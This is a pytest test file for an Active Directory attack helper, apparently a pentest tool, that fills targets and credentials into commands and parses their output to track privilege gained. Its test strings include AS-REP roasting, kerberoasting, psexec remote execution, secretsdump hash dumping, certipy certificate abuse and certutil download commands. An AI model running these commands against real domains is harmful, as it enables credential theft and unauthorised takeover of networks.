"""The parts that decide what to show and run: target substitution, placeholder
filling, readiness verdicts and evidence parsing."""
from __future__ import annotations

import adkit


def test_ladder_key_normalises_what_the_operator_types():
    assert adkit.ladder_key("NTLM") == "hash"
    assert adkit.ladder_key("no-creds") == "no_creds"
    assert adkit.ladder_key(" Null ") == "no_creds"
    assert adkit.ladder_key("TGS") == "tgs"
    assert adkit.ladder_key("unknown-state") == "unknown_state"


def test_apply_target_swaps_the_wadcoms_fixtures():
    cmd = "GetNPUsers.py test.local/ -dc-ip 10.10.10.1 -request"
    out = adkit.apply_target(cmd, domain="sevenkingdoms.local", dc="192.168.56.10")
    assert "sevenkingdoms.local" in out
    assert "-dc-ip 192.168.56.10" in out
    assert "test.local" not in out and "10.10.10.1" not in out


def test_apply_target_can_send_remote_exec_to_a_workstation():
    cmd = "impacket-psexec test.local/john:pass@10.10.10.1"
    out = adkit.apply_target(cmd, domain="lab.test", dc="192.168.56.10",
                             fixture="192.168.56.50")
    assert "@192.168.56.50" in out
    assert "lab.test" in out


def test_apply_target_fills_the_fallback_templates():
    out = adkit.apply_target("certipy req -u user@DOMAIN -dc-ip DC -target HOST",
                             domain="lab.test", dc="10.0.0.1", host="10.0.0.2")
    assert out == "certipy req -u user@lab.test -dc-ip 10.0.0.1 -target 10.0.0.2"


def test_apply_target_is_a_no_op_without_values():
    cmd = "GetNPUsers.py test.local/ -dc-ip 10.10.10.1"
    assert adkit.apply_target(cmd) == cmd


def test_fill_vars_reports_every_placeholder_it_cannot_fill():
    cmd = "impacket-getTGT DOMAIN/john:password123 -dc-ip DC"
    _, missing = adkit.fill_vars(cmd, {})
    assert missing == ["dc", "domain", "password", "user"]


def test_fill_vars_substitutes_credentials_and_keeps_flags_intact():
    cmd = "impacket-getTGT DOMAIN/john:password123 -dc-ip DC"
    filled, missing = adkit.fill_vars(cmd, {
        "domain": "lab.test", "user": "svc", "password": "hunter2",
        "dc": "10.0.0.1",
    })
    assert filled == "impacket-getTGT lab.test/svc:hunter2 -dc-ip 10.0.0.1"
    assert missing == []


def test_fill_vars_never_invents_adcs_values():
    cmd = "certipy req -u john@test.local -p password123 -ca CA_NAME -template TEMPLATE -target CA_IP"
    _, missing = adkit.fill_vars(cmd, {"user": "svc", "password": "p",
                                       "domain": "lab.test", "dc": "1.1.1.1"})
    assert missing == ["ca_ip", "ca_name", "template"]


def test_fill_vars_fills_the_username_argument_but_keeps_flags():
    cmd = "netexec smb 10.0.0.1 -u user -p PASS --groups"
    filled, missing = adkit.fill_vars(cmd, {"user": "svc", "password": "pw"})
    # `-u user` is a value the operator supplies, `-u` is the flag itself
    assert filled == "netexec smb 10.0.0.1 -u svc -p pw --groups"
    assert missing == []


def test_hashes_and_ccache_placeholders():
    cmd = "impacket-secretsdump -hashes aad3b435b51404eeaad3b435b51404ee:NTHASH lab.test/svc@10.0.0.1"
    filled, missing = adkit.fill_vars(cmd, {"hash": "deadbeef"})
    assert "deadbeef" in filled and "NTHASH" not in filled
    assert missing == []

    cmd = "export KRB5CCNAME=tgt.ccache; impacket-psexec -k -no-pass lab.test/svc@10.0.0.1"
    filled, missing = adkit.fill_vars(cmd, {})
    assert missing == ["ccache"]


def test_executable_of_skips_env_prefixes_and_comments():
    assert adkit.executable_of("FOO=1 BAR=2 /usr/bin/certipy req") == "/usr/bin/certipy"
    assert adkit.executable_of("# just a note") == ""
    assert adkit.executable_of("") == ""


def test_ports_needed_reads_the_transport():
    assert adkit.ports_needed("nxc smb 10.0.0.1 -u u -p p") == [445]
    assert adkit.ports_needed(
        "nxc smb 10.0.0.1 -u u -p p --kerberoasting") == [88, 445]
    assert adkit.ports_needed("impacket-psexec lab.test/u:p@10.0.0.1") == [445]
    assert adkit.ports_needed("impacket-wmiexec lab.test/u:p@10.0.0.1") == [135, 445]
    assert adkit.ports_needed("evil-winrm -i 10.0.0.1 -u u -p p") == [5985]
    assert adkit.ports_needed("Rubeus.exe kerberoast") == []
    assert adkit.ports_needed("impacket-getTGT lab.test/u:p") == [88]


def test_command_verdict_ranks_windows_only_and_missing_tools():
    assert adkit.command_verdict("certutil.exe -urlcache x y", set()) == (3, "windows-only")
    assert adkit.command_verdict("", None) == (4, "no command")
    rank, label = adkit.command_verdict("definitely-not-a-real-tool-xyz --flag", None)
    assert rank == 2 and label.startswith("missing ")


def test_command_verdict_blocks_on_closed_ports(monkeypatch):
    monkeypatch.setattr(adkit.shutil, "which", lambda name: "/usr/bin/" + name)
    rank, label = adkit.command_verdict("impacket-psexec lab.test/u:p@10.0.0.1", {88})
    assert rank == 1 and "445" in label


def test_command_verdict_accepts_a_command_whose_ports_are_open(monkeypatch):
    monkeypatch.setattr(adkit.shutil, "which", lambda name: "/usr/bin/" + name)
    cmd = "impacket-psexec lab.test/u:p@10.0.0.1"
    assert adkit.command_verdict(cmd, {135, 445}) == (0, "ready")


def test_parse_evidence_reads_a_secretsdump_line():
    out = ("[*] Dumping local SAM hashes\n"
           "Administrator:500:aad3b435b51404eeaad3b435b51404ee:"
           "31d6cfe0d16ae931b73c59d7e0c089c0:::\n")
    evidence = adkit.parse_evidence(out)
    assert evidence["account"] == "Administrator"
    assert evidence["hash"] == "31d6cfe0d16ae931b73c59d7e0c089c0"


def test_parse_evidence_reads_asrep_and_ccache_output():
    out = "$krb5asrep$23$svc@LAB.TEST:abc123\n[*] Saving ticket in svc.ccache\n"
    evidence = adkit.parse_evidence(out)
    assert evidence["user"] == "svc"
    assert evidence["asrep"].startswith("$krb5asrep$")
    assert evidence["ccache"] == "svc.ccache"


def test_parse_evidence_reads_pwn3d_and_kerbrute_output():
    assert adkit.parse_evidence("SMB 10.0.0.1 445 DC (Pwn3d!)")["shell"] == "pwn3d"
    assert adkit.parse_evidence("VALID USERNAME: svc@lab.test")["user"] == "svc"
    assert adkit.parse_evidence("  [+] 10.0.0.1 lab.test\\administrator:password1")["user"] == \
        "administrator"


def test_parse_evidence_reads_certipy_pfx_and_hash_output():
    out = ("[*] Got certificate\n"
           "[*] Saved PFX => svc.pfx\n"
           "[+] Got hash for 'svc@lab.test': 31d6cfe0d16ae931b73c59d7e0c089c0\n")
    evidence = adkit.parse_evidence(out)
    assert evidence["pfx"] == "svc.pfx"
    assert evidence["hash"] == "31d6cfe0d16ae931b73c59d7e0c089c0"
    assert evidence["account"] == "svc"
    assert adkit.state_from_evidence(evidence, "no_creds") == "hash"
    assert adkit.state_from_evidence({"pfx": "svc.pfx"}, "hash") == "pfx"


def test_domain_admin_is_only_claimed_on_krbtgt_or_full_dump():
    krbtgt = ("krbtgt:502:aad3b435b51404eeaad3b435b51404ee:"
              "31d6cfe0d16ae931b73c59d7e0c089c0:::\n")
    evidence = adkit.parse_evidence(krbtgt)
    assert evidence["domain_admin"] is True
    assert adkit.state_from_evidence(evidence, "hash") == "domain_admin"
    assert "domain_admin" not in adkit.parse_evidence(
        "Administrator:500:aad3b435b51404eeaad3b435b51404ee:"
        "31d6cfe0d16ae931b73c59d7e0c089c0:::")


def test_parse_evidence_returns_nothing_for_noise():
    assert adkit.parse_evidence("[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN") == {}


def test_state_from_evidence_prefers_the_strongest_credential():
    assert adkit.state_from_evidence({"password": "p"}, "no_creds") == "password"
    assert adkit.state_from_evidence({"hash": "h", "user": "u"}, "no_creds") == "hash"
    assert adkit.state_from_evidence({"tgs": "t", "ccache": "c"}, "no_creds") == "tgs"
    assert adkit.state_from_evidence({"ccache": "c"}, "no_creds") == "tgt"
    assert adkit.state_from_evidence({"shell": "x"}, "tgt") == "shell"
    assert adkit.state_from_evidence({"user": "u"}, "no_creds") == "username"


def test_an_asrep_hash_alone_does_not_advance_the_state():
    # crackable, but not a credential you can use yet
    assert adkit.state_from_evidence({"asrep": "$krb5asrep$..."}, "no_creds") == "no_creds"


def test_evidence_confidence_combines_independent_signals():
    krbtgt = "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::\n"
    signals = adkit.evidence_signals(krbtgt)
    assert adkit.evidence_confidence(signals, "domain_admin") >= 0.95
    weak = adkit.evidence_signals("Dumping domain credentials")
    assert adkit.evidence_confidence(weak, "domain_admin") < 0.95
    both = adkit.evidence_signals(krbtgt + "[*] Dumping Domain Credentials\n")
    assert adkit.evidence_confidence(both, "domain_admin") > \
        adkit.evidence_confidence(signals, "domain_admin")
    one = adkit.evidence_signals("SeImpersonatePrivilege enabled")
    assert adkit.evidence_confidence(one, "local_admin") < 0.7
    two = adkit.evidence_signals("NT AUTHORITY\\SYSTEM\nSeDebugPrivilege enabled")
    assert adkit.evidence_confidence(two, "local_admin") >= 0.7


def test_unknown_ladder_state_suggests_a_close_match():
    message = adkit.unknown_state_message("has", adkit.NEXT_STEPS)
    assert "did you mean 'hash'" in message
    assert "no ladder" in adkit.unknown_state_message("nonsense", adkit.NEXT_STEPS)


def test_tail_lines_elides_the_middle_of_long_output():
    out = "\n".join(f"line{i}" for i in range(50))
    tail = adkit.tail_lines(out, 5).splitlines()
    assert tail[0] == "\u2026 45 earlier line(s)"
    assert tail[-1] == "line49"
    assert adkit.tail_lines("a\nb", 5) == "a\nb"


def test_ladder_covers_every_state_the_cli_advertises():
    assert set(adkit.NEXT_STEPS) == {
        "no_creds", "username", "password", "hash", "tgt", "tgs", "shell",
        "pfx", "service_account", "adcs", "acl", "delegation", "local_admin",
        "trust", "domain_admin"}


def test_expanded_ladder_has_acl_delegation_and_trust_edges():
    assert adkit.classify_risk("ACL", "reset password", []) == "write"
    assert adkit.classify_risk("Delegation", "s4u", []) == "write"
    assert adkit.classify_risk("Trust", "dump trust key", []) == "privilege"
    assert adkit.classify_risk("Domain_Admin", "dcsync", []) == "privilege"
    graph = adkit.ladder_graph("lab.test", "10.0.0.1")
    assert "acl" in graph["hash"]
    assert "delegation" in graph["hash"]
    assert "trust" in graph["hash"]
    assert "domain_admin" in graph["hash"]
